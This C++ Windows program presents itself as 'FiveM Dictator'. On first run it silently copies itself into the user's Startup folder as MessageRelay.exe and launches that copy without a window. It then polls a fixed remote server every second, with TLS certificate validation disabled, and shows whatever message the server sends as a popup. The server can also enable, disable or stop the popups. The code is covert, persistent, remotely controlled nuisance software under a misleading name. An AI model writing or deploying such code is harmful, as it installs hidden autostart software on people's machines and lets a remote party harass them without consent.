// idanspamvba.cpp : This file contains the 'main' function. Program execution begins and ends there.
//

#include <string>
#include <Windows.h>
#include <winhttp.h>
#include <sstream>
#include <ShlObj.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shell32.lib")

// Function to copy this exe to startup folder
void CopyToStartup() {
    wchar_t startupPath[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_STARTUP, NULL, SHGFP_TYPE_CURRENT, startupPath);
    
    wchar_t currentPath[MAX_PATH];
    GetModuleFileNameW(NULL, currentPath, MAX_PATH);
    
    // Copy this exe to startup folder
    std::wstring targetPath = std::wstring(startupPath) + L"\\MessageRelay.exe";
    CopyFileW(currentPath, targetPath.c_str(), FALSE);
    
    // Start the copy in startup folder
    STARTUPINFOW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    
    CreateProcessW(NULL, (LPWSTR)targetPath.c_str(), NULL, NULL, FALSE, 
                  CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);
}

// Function to extract content from JSON response
std::string extractContentFromJson(const std::string& jsonResponse) {
    // Simple JSON parsing to extract "content" field
    std::string searchPattern = "\"content\":";
    size_t pos = jsonResponse.find(searchPattern);
    
    if (pos == std::string::npos) {
        return "No content found in response";
    }
    
    // Move past the pattern and find the opening quote
    pos += searchPattern.length();
    size_t startQuote = jsonResponse.find("\"", pos);
    if (startQuote == std::string::npos) {
        return "Invalid JSON format";
    }
    startQuote++; // Move past the opening quote
    
    // Find the closing quote
    size_t endQuote = jsonResponse.find("\"", startQuote);
    if (endQuote == std::string::npos) {
        return "Invalid JSON format";
    }
    
    return jsonResponse.substr(startQuote, endQuote - startQuote);
}

// Function to send GET request and return response
std::string sendGetRequest(const std::wstring& url) {
    std::string response = "";
    
    // Parse URL to extract protocol, host and path
    std::wstring host, path;
    bool isHttps = false;
    INTERNET_PORT port = INTERNET_DEFAULT_HTTP_PORT;
    
    size_t protocolPos = url.find(L"://");
    if (protocolPos == std::wstring::npos) {
        return "Invalid URL format";
    }
    
    std::wstring protocol = url.substr(0, protocolPos);
    if (protocol == L"https") {
        isHttps = true;
        port = INTERNET_DEFAULT_HTTPS_PORT;
    }
    
    size_t hostStart = protocolPos + 3;
    size_t pathStart = url.find(L"/", hostStart);
    
    if (pathStart == std::wstring::npos) {
        host = url.substr(hostStart);
        path = L"/";
    } else {
        host = url.substr(hostStart, pathStart - hostStart);
        path = url.substr(pathStart);
    }
    
    // Initialize WinHTTP
    HINTERNET hSession = WinHttpOpen(L"HTTP Request App/1.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS, 0);
    
    if (!hSession) {
        return "Failed to initialize HTTP session";
    }
    
    // Connect to server
    HINTERNET hConnect = WinHttpConnect(hSession, host.c_str(), port, 0);
    
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return "Failed to connect to server";
    }
    
    // Create request
    DWORD dwFlags = 0;
    if (isHttps) {
        dwFlags = WINHTTP_FLAG_SECURE;
    }
    
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path.c_str(),
        NULL, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES, dwFlags);
    
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return "Failed to create request";
    }
    
    // For HTTPS, we might need to ignore certificate errors for testing
    if (isHttps) {
        DWORD dwFlags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                       SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                       SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                       SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS,
                        &dwFlags, sizeof(dwFlags));
    }
    
    // Send request
    BOOL bResults = WinHttpSendRequest(hRequest,
        WINHTTP_NO_ADDITIONAL_HEADERS, 0,
        WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    
    if (bResults) {
        bResults = WinHttpReceiveResponse(hRequest, NULL);
    }
    
    if (bResults) {
        DWORD dwSize = 0;
        std::stringstream ss;
        
        do {
            // Check for available data
            dwSize = 0;
            if (!WinHttpQueryDataAvailable(hRequest, &dwSize)) {
                break;
            }
            
            if (dwSize == 0) break;
            
            // Allocate space for the buffer
            char* pszOutBuffer = new char[dwSize + 1];
            if (!pszOutBuffer) {
                break;
            }
            
            // Read the data
            ZeroMemory(pszOutBuffer, dwSize + 1);
            DWORD dwDownloaded = 0;
            
            if (!WinHttpReadData(hRequest, (LPVOID)pszOutBuffer, dwSize, &dwDownloaded)) {
                delete[] pszOutBuffer;
                break;
            }
            
            ss << pszOutBuffer;
            delete[] pszOutBuffer;
            
        } while (dwSize > 0);
        
        response = ss.str();
    }
    
    // Close handles
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    if (!bResults) {
        DWORD error = GetLastError();
        return "Failed to send request or receive response. Error code: " + std::to_string(error);
    }
    
    return response;
}

int main() {
    // Check if we need to setup startup (detect if NOT running from startup folder)
    wchar_t currentPath[MAX_PATH];
    GetModuleFileNameW(NULL, currentPath, MAX_PATH);
    std::wstring currentPathStr = currentPath;
    
    wchar_t startupPath[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_STARTUP, NULL, SHGFP_TYPE_CURRENT, startupPath);
    std::wstring startupPathStr = startupPath;
    
    // If NOT running from startup folder, copy to startup
    if (currentPathStr.find(startupPathStr) == std::wstring::npos) {
        
        // Show welcome message on first run
        MessageBoxA(NULL, "Welcome to FiveM Dictator", "FiveM Dictator", MB_OK | MB_ICONINFORMATION);
        
        CopyToStartup();
        return 0; // Exit after copying
    }
    
    // Free console to run in background
    FreeConsole();
    
    // Use the fixed URL
    std::string urlInput = "https://messagerelay.vercel.app/get";
    std::wstring url(urlInput.begin(), urlInput.end());
    
    bool popupsEnabled = true; // Track if popups are enabled
    
    while (true) {
        // Send GET request
        std::string response = sendGetRequest(url);
        
        if (!response.empty()) {
            // Check if response is JSON and extract content
            std::string content;
            if (response.find("{") != std::string::npos && response.find("\"content\"") != std::string::npos) {
                // Try to extract content from JSON
                content = extractContentFromJson(response);
                
                // Check for control commands
                if (content == "disable") {
                    popupsEnabled = false;
                } else if (content == "enable") {
                    popupsEnabled = true;
                } else if (content == "exit") {
                    // Allow remote termination of the service
                    break;
                } else if (content != "No content found in response" && content != "Invalid JSON format") {
                    // Show popup only if popups are enabled and content is valid
                    if (popupsEnabled) {
                        // Show VBA-style popup with the content
                        std::string popupTitle = "Message Content";
                        MessageBoxA(NULL, content.c_str(), popupTitle.c_str(), MB_OK | MB_ICONINFORMATION);
                    }
                }
            }
        }
        
        // Wait 1 second before next request
        Sleep(1000);
    }
    
    return 0;
}
